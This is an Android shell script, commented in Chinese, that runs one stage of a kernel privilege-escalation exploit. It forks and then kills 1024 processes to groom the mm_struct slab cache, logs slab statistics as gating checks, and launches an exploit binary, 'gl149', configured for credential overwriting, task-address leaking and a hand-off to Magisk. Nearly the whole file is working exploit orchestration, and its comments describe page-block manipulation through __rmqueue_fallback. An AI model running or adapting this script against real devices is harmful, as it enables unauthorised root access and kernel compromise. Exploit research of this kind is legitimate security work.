#!/system/bin/sh
# surplus1024_then_fire.sh — 单次实验 v2：1024 盈余 → 确认 slack>0 → 立刻点火
#
# 依据（2026-10-02 实测）：
#   fork 256 → 释放 → slack 3 秒内消失（规模不够，主导不了缓存）
#   fork 1024 → 释放 → slack=107 稳定 8 秒以上  ⇒ 用 1024
# exploit 的设计注释要求"我们的 mm_struct 分配必须主导目标页块，
# 迫使 mm_struct spray 走 __rmqueue_fallback() 把页块重标成 UNMOVABLE"。
#
# gate 数字同时写 stdout（adb 能收到）与文件 + sync——上次只写文件，panic 后丢了。

cd /data/local/tmp || exit 1
chmod 755 gl149 2>/dev/null
rm -f surplus5.log fire5.log

G() { grep '^mm_struct' /proc/slabinfo | awk '{printf "mm act=%s tot=%s slack=%s slabs=%s/%s", $2,$3,$3-$2,$14,$15}'; }
say() { echo "$1" | tee -a surplus5.log; }

say "gate-before : $(G)"

# 1) 造大盈余（必须 fork+exec 真二进制；shell 内建 sleep 走 vfork 不分配 mm）
i=0
while [ $i -lt 1024 ]; do
  /system/bin/sleep 40 &
  i=$((i+1))
done
sleep 3
say "gate-surplus: $(G)"

# 2) 集中释放 → 产生并稳住 slack
for p in $(jobs -p); do kill -9 $p 2>/dev/null; done
sleep 1
say "gate-release: $(G)"

# 3) 立刻点火（同一条 shell，无 adb 往返间隙）
GHOSTLOCK_CE=locked GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 \
  GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_FORCE_W1=1 \
  GHOSTLOCK_CHILD_EXIT_SECS=60 GHOSTLOCK_HANDOFF=magisk \
  setsid nohup ./gl149 >> fire5.log 2>&1 </dev/null &
sync
say "gate-at-fire: $(G)"
say "launched"
